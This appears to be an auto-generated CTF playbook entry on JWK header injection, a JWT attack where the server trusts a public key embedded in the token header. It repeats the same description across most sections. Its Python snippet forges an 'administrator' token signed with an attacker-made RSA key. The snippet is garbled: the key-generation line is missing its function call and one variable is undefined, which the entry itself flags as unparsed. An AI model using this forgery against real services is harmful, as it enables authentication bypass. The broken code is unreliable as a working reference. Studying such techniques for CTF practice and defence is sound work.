# CTF Web - JWT & JWE Token Attacks - JWK Header Injection (Crypto-Cat)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44BAC4311B84A317`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-jwt.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#jwk-header-injection-crypto-cat
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Server accepts JWK (JSON Web Key) embedded in JWT header without validation. Sign with attacker-generated RSA key, embed matching public key:

## Concept

Apply the documented JWK Header Injection (Crypto-Cat) technique when a challenge shows the same pattern.

## Objective

Apply the documented JWK Header Injection (Crypto-Cat) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- Server accepts JWK (JSON Web Key) embedded in JWT header without validation. Sign with attacker-generated RSA key, embed matching public key:
- JWK Header Injection (Crypto-Cat)

## Tools

python

## Phases

### analysis: Recognize JWK Header Injection (Crypto-Cat)

Server accepts JWK (JSON Web Key) embedded in JWT header without validation. Sign with attacker-generated RSA key, embed matching public key:

### exploitation: JWK Header Injection (Crypto-Cat)

Apply the documented jwk header injection (crypto-cat) technique with challenge-specific parameters and inspect the result.

```python
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
import jwt, base64

private_key = , 2048, default_backend())
public_numbers = private_key.public_key().public_numbers()

jwk = {
    "kty": "RSA",
    "kid": original_header['kid'],
    "e": base64.urlsafe_b64encode(public_numbers.e.to_bytes((public_numbers.e.bit_length() + 7) // 8, 'big')).rstrip(b'=').decode(),
    "n": base64.urlsafe_b64encode(public_numbers.n.to_bytes((public_numbers.n.bit_length() + 7) // 8, 'big')).rstrip(b'=').decode()
}
forged = jwt.encode({"sub": "administrator"}, private_key, algorithm='RS256', headers={'jwk': jwk})
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-jwt.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#jwk-header-injection-crypto-cat

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
